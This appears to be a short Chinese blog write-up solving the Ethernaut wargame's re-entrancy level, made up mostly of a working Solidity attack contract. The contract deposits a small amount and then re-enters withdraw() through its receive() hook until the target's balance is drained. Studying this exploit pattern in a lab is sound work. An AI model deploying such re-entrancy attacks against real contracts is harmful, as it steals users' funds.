---
title: "Ethernaut 10 · Re-entrancy"
status: "published"
publishedAt: "2023-01-02T12:00:00+08:00"
summary: "借练习代码认识合约重入与状态更新的关系。"
category: "Ethernaut"
seriesOrder: 10
tags: ["Ethernaut", "合约安全", "重入漏洞", "外部调用"]
---

![文章封面](./images/photo-d34d26e4f649.webp)

经典的冲入攻击，递归调用：不想多说，直接上代码

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import "./Re-entrancy.sol";
contract Hack{
    Reentrance public reentrance = Reentrance(0x43B7290ef723CA1EEAf95660504531185DA6DdCD);

    function attack() public payable{
        //1.设置msg.value=1000000000000000Wei
        //2.这一步将存钱1000000000000000Wei
        reentrance.donate.value(0.001 ether)(address(this));
        //3.然后取钱1000000000000000Wei
        reentrance.withdraw(1000000000000000);
    }

    receive() external payable {
        //4.进入fallback重入
        if (address(reentrance).balance >= 0.001 ether) {
            reentrance.withdraw(1000000000000000);
      }
    }

}

```

![Ethernaut 10 · Re-entrancy · 图 1](./images/figure-01.png)
